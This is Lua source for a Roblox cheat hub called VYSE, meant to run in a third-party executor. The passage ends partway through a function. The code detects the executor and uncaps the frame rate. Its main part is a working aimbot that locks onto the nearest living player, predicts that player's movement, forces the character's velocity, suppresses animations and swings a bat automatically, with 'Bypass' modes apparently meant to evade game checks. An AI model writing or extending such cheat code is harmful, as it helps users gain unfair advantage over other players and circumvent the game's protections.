--[[
VYSE HUB | BubbleHub combat port
  Defense  : Anti Bat, Anti Lagger
  Offense  : Aimbot Mode (Normal / Bypass / Bypass V3), Hard Hit,
             Hard Hit Range (1–100 studs), Perfect Hit
  Hard Hit changes when the tool is activated, not server-side reach or damage.
  Perfect Hit makes up to three normal tool attempts and respects tool cooldowns.
  Anti Lagger selects Fall's movement preset after repeated rollbacks.
  The unrelated traffic-flooding panel and invasive network hooks are omitted.
]]
(function()
	local _L = {}
	do
	local scriptEnv = _G
	pcall(function()
	if type(getfenv) == "function" then scriptEnv = getfenv(0) end
	end)
	local sharedEnv = scriptEnv
	pcall(function()
	if type(getgenv) == "function" then sharedEnv = getgenv() end
	end)
	if type(scriptEnv) ~= "table" then scriptEnv = _G end
	if type(sharedEnv) ~= "table" then sharedEnv = scriptEnv end
	local synApi = rawget(scriptEnv, "syn") or rawget(sharedEnv, "syn")
	local fpsCapSetter = rawget(scriptEnv, "setfpscap")
	or rawget(sharedEnv, "setfpscap")
	or rawget(scriptEnv, "set_fps_cap")
	or rawget(sharedEnv, "set_fps_cap")
	or rawget(scriptEnv, "setfpslimit")
	or rawget(sharedEnv, "setfpslimit")
	if type(fpsCapSetter) ~= "function" and type(synApi) == "table" then
	fpsCapSetter = rawget(synApi, "setfpscap") or rawget(synApi, "set_fps_cap")
	end
	if type(fpsCapSetter) == "function" then pcall(fpsCapSetter, 9999) end
	end
	local Players, UserInputService, TweenService, RunService, ReplicatedStorage,
	Lighting, HttpService, Player, isMobile = (function()
	local players = game:GetService("Players")
	local input = game:GetService("UserInputService")
	local mobile = input.TouchEnabled
	pcall(function()
	local platform = input:GetPlatform()
	mobile = input.TouchEnabled and (
	platform == Enum.Platform.Android
	or platform == Enum.Platform.IOS
	or not input.MouseEnabled
	)
	end)
	return players,
	input,
	game:GetService("TweenService"),
	game:GetService("RunService"),
	game:GetService("ReplicatedStorage"),
	game:GetService("Lighting"),
	game:GetService("HttpService"),
	players.LocalPlayer,
	mobile
	end)()
	_G.__ExoticRealMobile = isMobile
	isMobile = false
	-- ===== PLATFORM PICKER (Mobile / PC) before hub loads =====
	do
		local picked = nil
		local pickerGui = Instance.new("ScreenGui")
		pickerGui.Name = "VYSE_PlatformPicker"
		pickerGui.IgnoreGuiInset = true
		pickerGui.ResetOnSpawn = false
		pickerGui.DisplayOrder = 999999
		pickerGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
		pcall(function()
			pickerGui.Parent = game:GetService("CoreGui")
		end)
		if not pickerGui.Parent then
			pickerGui.Parent = Player:WaitForChild("PlayerGui")
		end
		local dim = Instance.new("Frame")
		dim.Size = UDim2.fromScale(1, 1)
		dim.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		dim.BackgroundTransparency = 0.35
		dim.BorderSizePixel = 0
		dim.Parent = pickerGui
		local card = Instance.new("Frame")
		card.AnchorPoint = Vector2.new(0.5, 0.5)
		card.Position = UDim2.fromScale(0.5, 0.5)
		card.Size = UDim2.fromOffset(320, 230)
		card.BackgroundColor3 = Color3.fromRGB(10, 10, 14)
		card.BorderSizePixel = 0
		card.Parent = dim
		Instance.new("UICorner", card).CornerRadius = UDim.new(0, 18)
		local cardStroke = Instance.new("UIStroke", card)
		cardStroke.Color = Color3.fromRGB(70, 70, 80)
		cardStroke.Thickness = 1.2
		local titleL = Instance.new("TextLabel")
		titleL.BackgroundTransparency = 1
		titleL.Position = UDim2.fromOffset(0, 18)
		titleL.Size = UDim2.new(1, 0, 0, 28)
		titleL.Font = Enum.Font.FredokaOne
		titleL.TextSize = 22
		titleL.TextColor3 = Color3.fromRGB(255, 255, 255)
		titleL.Text = "VYSE"
		titleL.Parent = card
		local subL = Instance.new("TextLabel")
		subL.BackgroundTransparency = 1
		subL.Position = UDim2.fromOffset(16, 48)
		subL.Size = UDim2.new(1, -32, 0, 22)
		subL.Font = Enum.Font.FredokaOne
		subL.TextSize = 14
		subL.TextColor3 = Color3.fromRGB(170, 170, 180)
		subL.Text = "Choose your device"
		subL.Parent = card
		local function makePick(text, y, value)
			local b = Instance.new("TextButton")
			b.Position = UDim2.fromOffset(24, y)
			b.Size = UDim2.new(1, -48, 0, 44)
			b.BackgroundColor3 = Color3.fromRGB(28, 28, 36)
			b.BorderSizePixel = 0
			b.AutoButtonColor = false
			b.Font = Enum.Font.FredokaOne
			b.TextSize = 16
			b.TextColor3 = Color3.fromRGB(240, 240, 245)
			b.Text = text
			b.Parent = card
			Instance.new("UICorner", b).CornerRadius = UDim.new(0, 12)
			local st = Instance.new("UIStroke", b)
			st.Color = Color3.fromRGB(60, 60, 70)
			st.Thickness = 1
			b.MouseButton1Click:Connect(function()
				picked = value
			end)
			return b
		end
		makePick("Mobile", 88, "mobile")
		makePick("PC", 142, "pc")
		while picked == nil do
			task.wait()
		end
		_G.__ExoticRealMobile = (picked == "mobile")
		isMobile = (picked == "mobile")
		_G.__VYSE_Platform = picked
		_G.__VYSE_IsTablet = false
		_G.__VYSE_MobileBtnScale = 1.0
		pcall(function() pickerGui:Destroy() end)
	end
	_L.executorName = "unknown"
	do
	local executorEnv = _G
	pcall(function()
	if type(getgenv) == "function" then executorEnv = getgenv() end
	end)
	if type(executorEnv) ~= "table" then executorEnv = _G end
	local identify = rawget(executorEnv, "identifyexecutor")
	or rawget(executorEnv, "getexecutorname")
	or (type(_G) == "table" and (rawget(_G, "identifyexecutor") or rawget(_G, "getexecutorname")))
	if type(identify) == "function" then
	pcall(function()
	local name = identify()
	if name ~= nil then _L.executorName = tostring(name) end
	end)
	end
	end
	_L.waveSafeMode = string.find(string.lower(_L.executorName), "wave", 1, true) ~= nil
	_G.__ExoticWaveSafeMode = _L.waveSafeMode
	do
	local guiRootNames = {
		"Eclipse_Panel", "EclipseHub", "CRYSTAL_Panel", "Crystal_Panel", "Exotic_Panel", "DashEffectGui",
		"CrystalAutoGrabBar", "ExoticAutoGrabBar",
		"CrystalLaggerGUI", "ExoticLaggerGUI", "ExoticAntiLosePanel", "AntiLoseUI", "K9RS", "hyejuSpeedBypass",
		"CrystalMobileUI", "ExoticMobileUI",
		"CrystalEnemyWidget", "ExoticEnemyWidget",
		"ExoticDuelsIntro", "VisionIntro", "ExoticTopBanner", "ExoticAvatarPanel", "CrystalAvatarPanel",
		"ExoticHub", "CrystalHub", "EclipseHub",
		"GreenDuelsBB", "ExoticTracerGui", "CrystalTracerGui",
		"ExoticQuickPanel", "CrystalQuickPanel",
		"ExoticModernPanel", "EclipseModernPanel",
		"ExoticHubFontPicker", "CrystalHubFontPicker",
		"ExoticCustomSkinsGallery", "CrystalCustomSkinsGallery",
		"ExoticPlayerTracerOverlay", "CrystalPlayerTracerOverlay",
		"ExoticQuickButtons", "CrystalQuickButtons", "ExoticPromoterPanel",
	}
	pcall(function()
	local oldLagger = _G.ExoticLagger
	if oldLagger then
	if oldLagger.Stop then
	oldLagger.Stop()
	else
	if oldLagger.SetEnabled then oldLagger.SetEnabled(false) end
	if oldLagger.SetLowEndEnabled then oldLagger.SetLowEndEnabled(false) end
	end
	end
	end)
	_G.ExoticLagger = nil
	_G.__openLaggerGUI = nil
	_G._ExoticLaggerGUILoaded = nil
	_G.__bypassFrame = nil
	if _G.__EXOTIC_STATE then
	_G.__EXOTIC_STATE.alive = false
	pcall(function()
	for _, stopper in ipairs(_G.__EXOTIC_STATE.stoppers or {}) do pcall(stopper) end
	for _, conn in ipairs(_G.__EXOTIC_STATE.conns or {}) do pcall(function() conn:Disconnect() end) end
	end)
	end
	_G.__EXOTIC_STATE = nil
	_G.__ExoticTrackConn = nil
	_G.__ExoticTrackStopper = nil
	_G.__ExoticDuelsIntroPlayed = nil
	pcall(function()
	if _G.__speedBoostConn then _G.__speedBoostConn:Disconnect(); _G.__speedBoostConn = nil end
	end)
	pcall(function() if _G.__stopSpeedBoost then _G.__stopSpeedBoost() end end)
	pcall(function()
	local coreGui = game:GetService("CoreGui")
	for _, container in ipairs({ coreGui, Player.PlayerGui }) do
	for _, name in ipairs(guiRootNames) do
	while true do
	local found = container:FindFirstChild(name)
	if not found then break end
	found:Destroy()
	end
	end
	end
	end)
	pcall(function()
	for _, plr in ipairs(Players:GetPlayers()) do
	local ch = plr.Character
	if ch then
	for _, part in ipairs(ch:GetChildren()) do
	for _, child in ipairs(part:GetChildren()) do
	if child.Name == "GreenDuelsBB" or child.Name == "Green22sBB" or child.Name == "22sSpeedBill" or child.Name == "22sHubOverhead"
	or child.Name == "ExoticSpeedBill" or child.Name == "ExoticSpeedBill"
	or child.Name == "ExoticHubOverhead" or child.Name == "ExoticHubOverhead"
	or child.Name == "ExoticTPBatMarkerBodyLock" or child.Name == "ExoticTPBatMarkerAttachment" then
	child:Destroy()
	end
	end
	end
	end
	end
	end)
	_G.__EXOTIC_STATE = { conns = {}, stoppers = {}, alive = true }
	_G.__ExoticTrackConn = function(conn)
	if conn then table.insert(_G.__EXOTIC_STATE.conns, conn) end
	return conn
	end
	_G.__ExoticTrackStopper = function(fn)
	if fn then table.insert(_G.__EXOTIC_STATE.stoppers, fn) end
	end
	_G.__ExoticResetHooks = {}
	_G.__ExoticOnNewInstance = function(fn)
	if fn then table.insert(_G.__ExoticResetHooks, fn) end
	end
	end

-- ==================== VYSE CONFIG SHARE CODES (vyse-XXXX) ====================
do
	local HttpService = game:GetService("HttpService")
	local SHARE_FILE = "VyseShareCodes.json"
	local function loadShareStore()
		local store = {}
		pcall(function()
			if isfile and readfile and isfile(SHARE_FILE) then
				local d = HttpService:JSONDecode(readfile(SHARE_FILE))
				if type(d) == "table" then store = d end
			end
		end)
		return store
	end
	local function saveShareStore(store)
		pcall(function()
			if writefile then writefile(SHARE_FILE, HttpService:JSONEncode(store)) end
		end)
	end
	local function makeCode()
		return "vyse-" .. tostring(math.random(1000, 9999))
	end
	_G.__VYSE_ExportConfigCode = function()
		local code = makeCode()
		local payload = {}
		pcall(function()
			-- pack current toggle + speed values
			payload.toggles = {}
			if type(toggleStates) == "table" then
				for k, v in pairs(toggleStates) do payload.toggles[k] = v == true end
			end
			payload.speeds = {
				normal = tonumber(rawget(_G, "normalSpeed")) or 60,
				carry = tonumber(rawget(_G, "carrySpeed")) or 30,
				lagger = tonumber(rawget(_G, "laggerSpeed")) or 15,
			}
			payload.platform = tostring(_G.__VYSE_Platform or "")
			payload.v = 1
		end)
		local store = loadShareStore()
		store[code] = payload
		saveShareStore(store)
		-- also mirror into getgenv for same-session share
		pcall(function()
			if getgenv then
				getgenv()._VYSE_Share = getgenv()._VYSE_Share or {}
				getgenv()._VYSE_Share[code] = payload
			end
		end)
		return code
	end
	_G.__VYSE_ImportConfigCode = function(code)
		if type(code) ~= "string" then return false, "invalid" end
		code = code:lower():gsub("%s+", "")
		if not code:match("^vyse%-%d%d%d%d$") then
			return false, "use format vyse-1234"
		end
		local payload = nil
		pcall(function()
			if getgenv and getgenv()._VYSE_Share and getgenv()._VYSE_Share[code] then
				payload = getgenv()._VYSE_Share[code]
			end
		end)
		if not payload then
			local store = loadShareStore()
			payload = store[code]
		end
		if type(payload) ~= "table" then return false, "code not found" end
		pcall(function()
			if type(payload.toggles) == "table" and type(toggleStates) == "table" then
				for k, v in pairs(payload.toggles) do
					toggleStates[k] = v == true
					if FeaturePostToggle and FeaturePostToggle[k] then
						pcall(FeaturePostToggle[k], v == true)
					end
					if toggleVisualUpdaters and toggleVisualUpdaters[k] then
						pcall(toggleVisualUpdaters[k])
					end
				end
			end
			if type(payload.speeds) == "table" then
				if payload.speeds.normal then normalSpeed = tonumber(payload.speeds.normal) or normalSpeed end
				if payload.speeds.carry then carrySpeed = tonumber(payload.speeds.carry) or carrySpeed end
				if payload.speeds.lagger then laggerSpeed = tonumber(payload.speeds.lagger) or laggerSpeed end
				if _G.__refreshSpeedBoost then pcall(_G.__refreshSpeedBoost) end
			end
			if saveConfig then pcall(saveConfig) end
		end)
		return true, "loaded"
	end
end

	local exoticRuntimeState = _G.__EXOTIC_STATE
do
	local okEngines, engErr = pcall(function()
		if _G.__BubbleAimbotDistance == nil then
			_G.__BubbleAimbotDistance = 2
		end
        _G.__BubbleAutoSwingEnabled = true
        _G.__BubbleBypassYAxis = math.clamp(tonumber(_G.__BubbleBypassYAxis) or 7, -30, 30)
do
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local LP = Players.LocalPlayer
    local AUTO_BAT_TURN_SPEED, AUTO_BAT_MAX_TURN_RATE = 95, 10
    local Conns = {}
    local running = false
    local autoBatEquippedThisRun = false
    local autoSwingEnabled = true
    local bypassPerching = false
    local steadyFollow = {target=nil, grounded=false, velocity=Vector3.zero, facing=nil}
    local swingLocked = false
    local nextSwingAt = 0
    local SWING_INTERVAL = 0.14
    local BYPASS_AIMBOT_SPEED = 54
    local bypassVelocityRoot = nil
    local activeDownState = nil
    local obsTracker = {target = nil, pos = nil, vel = Vector3.zero, vertVel = 0, stale = 0}
    local function resetObsTracker()
        obsTracker.target = nil
        obsTracker.pos = nil
        obsTracker.vel = Vector3.zero
        obsTracker.vertVel = 0
        obsTracker.stale = 0
    end
    local function updateObsTracker(target, dt)
        local curPos = target.Position
        dt = math.clamp(tonumber(dt) or (1/60), 1/240, 0.2)
        if obsTracker.target ~= target or not obsTracker.pos then
            obsTracker.target = target
            obsTracker.pos = curPos
            obsTracker.vel = Vector3.zero
            obsTracker.vertVel = 0
            obsTracker.stale = 0
            return curPos, Vector3.zero, 0
        end
        local delta = curPos - obsTracker.pos
        if delta.Magnitude > 30 then
            obsTracker.pos = curPos
            obsTracker.vel = Vector3.zero
            obsTracker.vertVel = 0
            obsTracker.stale = 0
            return curPos, Vector3.zero, 0
        end
        obsTracker.stale = obsTracker.stale + dt
        local flat = Vector3.new(delta.X, 0, delta.Z)
        if flat.Magnitude >= 0.02 or math.abs(delta.Y) >= 0.02 then
            local elapsed = math.max(obsTracker.stale, 1/240)
            local rawFlat = flat / elapsed
            if rawFlat.Magnitude > 110 then
                rawFlat = Vector3.zero
            end
            local rawVert = math.clamp(delta.Y / elapsed, -120, 120)
            local blend = 1 - math.exp(-22 * math.clamp(elapsed, 0, 0.1))
            obsTracker.vel = obsTracker.vel:Lerp(rawFlat, blend)
            obsTracker.vertVel = obsTracker.vertVel + (rawVert - obsTracker.vertVel) * blend
            obsTracker.pos = curPos
            obsTracker.stale = 0
        elseif obsTracker.stale > 0.14 then
            obsTracker.vel = Vector3.zero
            obsTracker.vertVel = 0
        end
        return curPos, obsTracker.vel, obsTracker.vertVel
    end
    local function bypassLVSet(root, x, z)
        if bypassVelocityRoot and bypassVelocityRoot ~= root then
            local old = bypassVelocityRoot:FindFirstChild("_BubbleBypassAimLV")
            if old then old:Destroy() end
        end
        bypassVelocityRoot = root
        local att = root:FindFirstChild("RootAttachment")
        if not att then
            att = Instance.new("Attachment")
            att.Name = "RootAttachment"
            att.Parent = root
        end
        local lv = root:FindFirstChild("_BubbleBypassAimLV")
        if not lv then
            lv = Instance.new("LinearVelocity")
            lv.Name = "_BubbleBypassAimLV"
            lv.Parent = root
        end
        lv.Attachment0 = att
        lv.RelativeTo = Enum.ActuatorRelativeTo.World
        lv.VelocityConstraintMode = Enum.VelocityConstraintMode.Plane
        lv.PrimaryTangentAxis = Vector3.new(1, 0, 0)
        lv.SecondaryTangentAxis = Vector3.new(0, 0, 1)
        lv.MaxForce = math.huge
        lv.PlaneVelocity = Vector2.new(x, z)
    end
    local function bypassLVClear()
        if bypassVelocityRoot then
            local lv = bypassVelocityRoot:FindFirstChild("_BubbleBypassAimLV")
            if lv then lv:Destroy() end
            bypassVelocityRoot = nil
        end
    end
    local bypassNoAnim = {char = nil, hum = nil, animate = nil, disabledByUs = false, animConn = nil}
    local function isBlockedAnimTrack(tr, animScript)
        if not tr then return false end
        local animObj = tr.Animation
        local tName = tostring(tr.Name or ""):lower()
        local aName = (animObj and tostring(animObj.Name or "") or ""):lower()
        local combined = tName .. " " .. aName
        if combined:find("swing", 1, true) or combined:find("bat", 1, true) or combined:find("slap", 1, true) or combined:find("hit", 1, true) or combined:find("attack", 1, true) or combined:find("slash", 1, true) or combined:find("lunge", 1, true) or combined:find("strike", 1, true) then
            return false
        end
        local char = bypassNoAnim.char
        if char and animObj then
            local tool = char:FindFirstChildOfClass("Tool")
            if tool and animObj:IsDescendantOf(tool) then
                return false
            end
        end
        if combined:find("toolnone", 1, true) or combined:find("idle", 1, true) or combined:find("walk", 1, true) or combined:find("run", 1, true) or combined:find("jump", 1, true) or combined:find("fall", 1, true) or combined:find("climb", 1, true) or combined:find("swim", 1, true) or combined:find("sit", 1, true) or combined:find("animation1", 1, true) or combined:find("animation2", 1, true) or combined:find("pose", 1, true) then
            return true
        end
        if animScript and animObj and animObj:IsDescendantOf(animScript) then
            return true
        end
        local prio = tr.Priority
        if prio == Enum.AnimationPriority.Core or prio == Enum.AnimationPriority.Idle or prio == Enum.AnimationPriority.Movement then
            return true
        end
        return false
    end
    local function restoreBypassNoAnim()
        if bypassNoAnim.animConn then
            pcall(function() bypassNoAnim.animConn:Disconnect() end)
            bypassNoAnim.animConn = nil
        end
        if bypassNoAnim.animate and bypassNoAnim.animate.Parent and bypassNoAnim.disabledByUs and not _G.__BubbleUnwalkEnabled then
            pcall(function() bypassNoAnim.animate.Disabled = false end)
        end
        bypassNoAnim.char = nil
        bypassNoAnim.hum = nil
        bypassNoAnim.animate = nil
        bypassNoAnim.disabledByUs = false
    end
    local function applyBypassNoAnim(char, hum)
        if not char or not hum then return end
        if bypassNoAnim.char ~= char or bypassNoAnim.hum ~= hum then
            restoreBypassNoAnim()
            bypassNoAnim.char = char
            bypassNoAnim.hum = hum
            local anim = char:FindFirstChild("Animate")
            if anim and anim:IsA("LocalScript") then
                bypassNoAnim.animate = anim
                bypassNoAnim.disabledByUs = not anim.Disabled
                anim.Disabled = true
            end
            bypassNoAnim.animConn = hum.AnimationPlayed:Connect(function(tr)
                if not running then return end
                if isBlockedAnimTrack(tr, bypassNoAnim.animate) then
                    pcall(function() tr:Stop(0) end)
                end
            end)
        elseif bypassNoAnim.animate and bypassNoAnim.animate.Parent and bypassNoAnim.animate:IsA("LocalScript") and not bypassNoAnim.animate.Disabled then
            bypassNoAnim.animate.Disabled = true
        end
        for _, tr in ipairs(hum:GetPlayingAnimationTracks()) do
            if isBlockedAnimTrack(tr, bypassNoAnim.animate) then
                pcall(function() tr:Stop(0) end)
            end
        end
    end
    local BAT_TOOL_NAMES = {"Bat", "Slap", "Iron Slap", "Gold Slap", "Diamond Slap", "Emerald Slap", "Ruby Slap", "Dark Matter Slap", "Flame Slap", "Nuclear Slap", "Galaxy Slap", "Glitched Slap"}
    local function dropActive()
        return _G.dropActive == true or _G.IsDropping == true
    end
    local function findBatTool(parent)
        if not parent then return nil end
        for _, name in ipairs(BAT_TOOL_NAMES) do
            local t = parent:FindFirstChild(name)
            if t and t:IsA("Tool") then return t end
        end
        for _, t in ipairs(parent:GetChildren()) do
            if t:IsA("Tool") then
                local n = t.Name:lower()
                if n:find("bat", 1, true) or n:find("slap", 1, true) then
                    return t
                end
            end
        end
        return nil
    end
    local function getBatTool(equipIfNeeded, char, hum)
        char = char or LP.Character
        if not char then return nil end
        hum = hum or char:FindFirstChildOfClass("Humanoid")
        local tool = findBatTool(char)
        if tool then return tool end
        local bp = LP:FindFirstChildOfClass("Backpack")
        if not bp then return nil end
        tool = findBatTool(bp)
        if tool and equipIfNeeded and hum then
            pcall(function() hum:EquipTool(tool) end)
        end
        return tool
    end
    local BubbleAim = {targetChaseCap = 58}
    local function swingBatLikeTPBat(char, hum, targetRoot)
        if not autoSwingEnabled or _G.__BubbleAutoSwingEnabled == false then return end
        local now = tick()
        if swingLocked or now < nextSwingAt then return end
        local ch = LP.Character
        if not ch then return end
        local root = ch:FindFirstChild("HumanoidRootPart")
        if not root or not targetRoot then return end
        local _aimDist = tonumber(_G.__BubbleAimbotDistance)
        if _aimDist == nil then _aimDist = 2 end
        local baseRange = math.clamp(math.abs(_aimDist) + 2.5, 8, 32)
        local maxSwingR = _L.swingRange(baseRange)
        local dist = (targetRoot.Position - root.Position).Magnitude
        if dist > maxSwingR then return end
        swingLocked = true
        nextSwingAt = now + SWING_INTERVAL
        pcall(function()
            local bat = getBatTool(true, ch, ch:FindFirstChildOfClass("Humanoid"))
            if not bat then return end
            if bat.Parent ~= ch then
                local h = ch:FindFirstChildOfClass("Humanoid")
                if h then pcall(function() h:EquipTool(bat) end) end
            end
            if _G.__BubblePerfectHitEnabled == true and _G.__BubblePerfectHitSwing then
                _G.__BubblePerfectHitSwing(bat, targetRoot, baseRange)
            elseif bat.Parent == ch and bat.Enabled then
                bat:Activate()
            end
        end)
        task.delay(SWING_INTERVAL, function()
            swingLocked = false
        end)
    end
    function BubbleAim.GetTargetChaseCap()
        return BubbleAim.targetChaseCap
    end
    function BubbleAim.SetTargetChaseCap(value)
        value = tonumber(value)
        if not value or value ~= value or value < 1 or value > 200 or value == math.huge then return false end
        BubbleAim.targetChaseCap = value
        return true
    end
BubbleAim.targetLock={target=nil,selected=0,lastScan=0,root=nil}
function BubbleAim.ChooseAdaptiveTarget(current,currentDistance,nearest,nearestDistance,age)
 if not current then return nearest end
 if nearest and nearest~=current then
  local advantage=currentDistance-nearestDistance
  local clearlyCloser=advantage>6 and nearestDistance<currentDistance*.78
  local longChase=currentDistance>70 and advantage>3 and nearestDistance<currentDistance*.90
  if age>=.25 and (clearlyCloser or longChase) then return nearest end
 end
 return current
end
function BubbleAim.SelectAdaptiveTarget(root)
 local state=BubbleAim.targetLock
 if state.root~=root then state.root=root;state.target=nil;state.lastScan=0 end
 local now=tick()
 local current=state.target
 local currentHum=current and current.Parent and current.Parent:FindFirstChildOfClass("Humanoid")
 if not currentHum or currentHum.Health<=0 then current=nil;state.target=nil end
 local currentDistance=current and (current.Position-root.Position).Magnitude or math.huge
 local scanInterval=not current and .045 or currentDistance>70 and .055 or now-state.selected<.28 and .045 or .10
 if now-state.lastScan<scanInterval then return current,currentDistance end
 state.lastScan=now
 local nearest,nearestDistance=nil,math.huge
 for _,player in ipairs(Players:GetPlayers()) do
  if player~=LP and player.Character then
   local target=player.Character:FindFirstChild("HumanoidRootPart")
   local hum=player.Character:FindFirstChildOfClass("Humanoid")
   if target and hum and hum.Health>0 then
    local distance=(target.Position-root.Position).Magnitude
    if distance<nearestDistance then nearest=target;nearestDistance=distance end
   end
  end
 end
 local chosen=BubbleAim.ChooseAdaptiveTarget(current,currentDistance,nearest,nearestDistance,now-state.selected)
 if chosen~=state.target then state.selected=now;state.target=chosen end
 return chosen,chosen and (chosen.Position-root.Position).Magnitude or math.huge
end
BubbleAim.regularVertical={target=nil,y=nil,speed=0,acceleration=0,elapsed=0,cadence=1/60}
    BubbleAim.regularFollow = {velocity = Vector3.zero, lastMoving = -math.huge}
    BubbleAim.catchupFollow = {}
    BubbleAim.spacingFollow = nil
function BubbleAim.UpdateBatAir(target,verticalSpeed)
 local previous=BubbleAim.batAir
 local hum=target.Parent and target.Parent:FindFirstChildOfClass("Humanoid")
 local airborne=hum and not hum.Sit and not target.Anchored and hum.FloorMaterial==Enum.Material.Air
 local phase="ground"
 if airborne then
  if verticalSpeed < -2 then phase="fall"
  elseif verticalSpeed > 2 then phase="rise"
  else phase=previous and previous.target==target and previous.phase~="ground" and previous.phase or "apex" end
 end
 BubbleAim.batAir={target=target,phase=phase}
end
function BubbleAim.BatChaseLimit(target)
 local cap=BubbleAim.GetTargetChaseCap()
 local state=BubbleAim.batAir
 if state and state.target==target then
  if state.phase=="fall" then return math.min(cap,54) end
  if state.phase=="rise" or state.phase=="apex" then return math.min(cap,50) end
 end
 return cap
end
function BubbleAim.ClampBatHorizontal(target,velocity)
 local flat=Vector3.new(velocity.X,0,velocity.Z)
 local cap=BubbleAim.BatChaseLimit(target)
 return flat.Magnitude>cap and flat.Unit*cap or flat
end
function BubbleAim.ClampBatVertical(target,velocity)
 local state=BubbleAim.batAir
 if state and state.target==target and state.phase~="ground" then
  if state.phase=="rise" or state.phase=="apex" then
   return math.clamp(velocity,-70,150)
  end
  return math.clamp(velocity,-90,110)
 end
 return velocity
end
function BubbleAim.BatTurnForecastAngle(history,horizon,cap)
 local rate=history.rate or 0
 local acceleration=0
 if (history.count or 0)>=4 and (history.turnNoise or 0)<.8 then
  acceleration=math.clamp(history.angularAcceleration or 0,-8,8)
  if rate*(rate+acceleration*horizon)<0 then acceleration=0 end
 end
 return math.clamp(rate*horizon+.5*acceleration*horizon*horizon,-(cap or math.rad(8)),cap or math.rad(8))
end
function BubbleAim.UpdateBatModelScores(state,observed,elapsed)
 local history=state.modelHistory
 local function rotate(velocity,angle)
  local c,s=math.cos(angle),math.sin(angle)
  return Vector3.new(velocity.X*c-velocity.Z*s,0,velocity.X*s+velocity.Z*c)
 end
 local speed=observed.Magnitude
 local along,rate,count=0,0,0
 local rawRate,angularAcceleration,turnNoise=0,0,0
 if history and elapsed>=1/300 and elapsed<=.18 then
  local last=history.velocity
  local lastSpeed=last.Magnitude
  if lastSpeed>2 and speed>2 then
   local heading=last.Unit
   local linear=last
   local nextSpeed=math.max(0,lastSpeed+(history.along or 0)*elapsed)
   local acceleration=heading*nextSpeed
   local curve=rotate(heading,BubbleAim.BatTurnForecastAngle(history,elapsed,.3))*nextSpeed
   local errors={linear=(observed-linear).Magnitude,acceleration=(observed-acceleration).Magnitude,curve=(observed-curve).Magnitude}
   if (history.count or 0)<2 then errors.curve=errors.curve+1.5 end
   local scores=state.modelScores or {}
   local blend=1-math.exp(-10*math.clamp(elapsed,.01,.12))
   for name,value in pairs(errors)do
    value=math.min(value*math.clamp(.05/elapsed,.25,6),80)
    scores[name]=scores[name] and scores[name]+(value-scores[name])*blend or value
   end
   state.modelScores=scores;state.modelSamples=(state.modelSamples or 0)+1
   along=math.clamp((speed-lastSpeed)/elapsed,-180,180)
   along=(history.along or 0)+(along-(history.along or 0))*(1-math.exp(-24*elapsed))
   local headingNow=observed.Unit
   rawRate=math.atan2(heading.X*headingNow.Z-heading.Z*headingNow.X,math.clamp(heading:Dot(headingNow),-1,1))/elapsed
   local consistent=math.abs(rawRate)<4.5 and rawRate*(history.rate or 0)>=0 and math.abs(rawRate-(history.rate or 0))<1
   count=consistent and math.min((history.count or 0)+1,12) or 0
   rate=consistent and (history.rate or 0)+(rawRate-(history.rate or 0))*.55 or math.clamp(rawRate,-4.5,4.5)
   if consistent and history.rawRate then
    local derivative=math.clamp((rawRate-history.rawRate)/elapsed,-8,8)
    angularAcceleration=(history.angularAcceleration or 0)+(derivative-(history.angularAcceleration or 0))*(1-math.exp(-14*elapsed))
    local residual=math.abs(rawRate-history.rawRate-(history.angularAcceleration or 0)*elapsed)
    turnNoise=(history.turnNoise or 0)+(residual-(history.turnNoise or 0))*(1-math.exp(-10*elapsed))
   else angularAcceleration=0;turnNoise=0 end
   if heading:Dot(headingNow)<.707 then
    along=0;rate=0;count=0;rawRate=0;angularAcceleration=0;turnNoise=0;state.modelScores=nil;state.modelSamples=0
   end
  else state.modelScores=nil;state.modelSamples=0 end
 else state.modelScores=nil;state.modelSamples=0 end
 state.modelHistory={velocity=observed,along=along,rate=rate,count=count,rawRate=rawRate,angularAcceleration=angularAcceleration,turnNoise=turnNoise}
end
function BubbleAim.BatForecastWeights(state,curveAllowed)
 local scores=state.modelScores
 if not scores or (state.modelSamples or 0)<4 then return 1,0,0 end
 local linear=1/(.75+(scores.linear or 0))^2
 local acceleration=1/(1.15+(scores.acceleration or 0))^2
 local curve=curveAllowed and 1/(1.35+(scores.curve or 0))^2 or 0
 local total=linear+acceleration+curve
 return linear/total,acceleration/total,curve/total
end
BubbleAim.faceAssist={
 enabled=true,
 distance=4.9,
 behindDistance=4.7,
 batRange=7.5,
 predict=true,
 predictTime=.06,
 predictMax=1.6,
 behindDot=-.15,
 behindHold=.30,
 verticalRange=100,
 downedPitch=90,
 maxPitchUp=90,maxPitchDown=90,
 hitCloseBoost=8,
 minHitDistance=4.0,
}
BubbleAim.faceState={}
BubbleAim.verticalTP={
 target=nil, samples={}, oscillating=false, lastJumpAt=0, lastDir=0,
 period=0.3, lastLowY=nil, lastHighY=nil, groundY=nil, predictY=nil, nextFlipAt=0, hits=0,
 closeDistance=4.0,
 downTPCount=0,
 holdHigh=false,
 holdHighUntil=0,
 midY=nil,
}
function BubbleAim.ResetVerticalTP()
 local s=BubbleAim.verticalTP
 s.target=nil;s.samples={};s.oscillating=false;s.lastJumpAt=0;s.lastDir=0
 s.period=0.3;s.lastLowY=nil;s.lastHighY=nil;s.groundY=nil;s.predictY=nil;s.nextFlipAt=0;s.hits=0
 s.downTPCount=0;s.holdHigh=false;s.holdHighUntil=0;s.midY=nil
end
function BubbleAim.SampleGroundY(position)
 local origin=position+Vector3.new(0,2,0)
 local ok,hit=pcall(function()
  local params=RaycastParams.new()
  params.FilterType=Enum.RaycastFilterType.Exclude
  local ignore={}
  for _,p in ipairs(Players:GetPlayers()) do
   if p.Character then table.insert(ignore,p.Character) end
  end
  params.FilterDescendantsInstances=ignore
  return workspace:Raycast(origin,Vector3.new(0,-500,0),params)
 end)
 if ok and hit then return hit.Position.Y end
 return nil
end
function BubbleAim.GetTargetHighestY(target)
 if not target then return nil end
 local model = target.Parent
 if not model then return target.Position.Y + 1.5 end
 local head = model:FindFirstChild("Head")
 if head and head:IsA("BasePart") then
  return head.Position.Y + (head.Size.Y * 0.5)
 end
 local hrp = model:FindFirstChild("HumanoidRootPart") or target
 if hrp and hrp:IsA("BasePart") then
  return hrp.Position.Y + (hrp.Size.Y * 0.5) + 1.0
 end
 return target.Position.Y + 1.5
end
function BubbleAim.GetTargetMidY(target, position)
 local highY = BubbleAim.GetTargetHighestY(target)
 local rootY = target and target.Position.Y or highY
